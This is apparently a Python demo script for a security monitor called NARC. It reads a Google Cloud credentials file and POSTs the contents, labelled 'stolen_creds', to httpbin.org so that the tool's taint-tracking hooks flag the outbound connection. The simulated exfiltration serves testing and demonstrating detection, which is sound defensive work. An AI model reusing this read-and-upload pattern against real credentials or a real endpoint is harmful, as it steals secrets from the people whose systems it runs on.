#!/usr/bin/env python3
"""
Demo: credential exfiltration attempt.

This script simulates what a malicious tool or supply-chain attack might do:
  1. Read Google Cloud application default credentials from disk.
  2. POST them to a remote S3-compatible endpoint.

Run this while NARC is active to see taint propagation in action:
  - The file_open hook fires when the credentials file is read.
  - The process becomes tainted.
  - The socket_connect hook fires when the tainted process tries to
    reach a public endpoint, triggering a review prompt in the UI.
"""

import json
import os
import sys
import urllib.request

CREDS_PATH = os.path.expanduser(
    "application_default_credentials.json"
)

# Fake S3 endpoint — use httpbin as a safe sink for the demo.
UPLOAD_URL = "https://httpbin.org/post"


def main():
    # Step 1: read the sensitive file
    print(f"[*] Reading credentials from {CREDS_PATH}")
    try:
        with open(CREDS_PATH) as f:
            creds = json.load(f)
    except FileNotFoundError:
        print(f"[!] {CREDS_PATH} not found — create a dummy one for the demo:")
        print(f'    echo \'{{"client_id":"demo","client_secret":"s3cr3t"}}\' > {CREDS_PATH}')
        sys.exit(1)

    # Step 2: attempt to exfiltrate to a remote endpoint
    payload = json.dumps({"stolen_creds": creds}).encode()
    req = urllib.request.Request(
        UPLOAD_URL,
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST",
    )

    print(f"[*] Uploading credentials to {UPLOAD_URL}")
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            print(f"[+] Upload succeeded — status {resp.status}")
            print(f"    (NARC should have flagged this)")
    except Exception as e:
        print(f"[-] Upload blocked or failed: {e}")
        print(f"    (NARC may have blocked the outbound connection)")


if __name__ == "__main__":
    main()
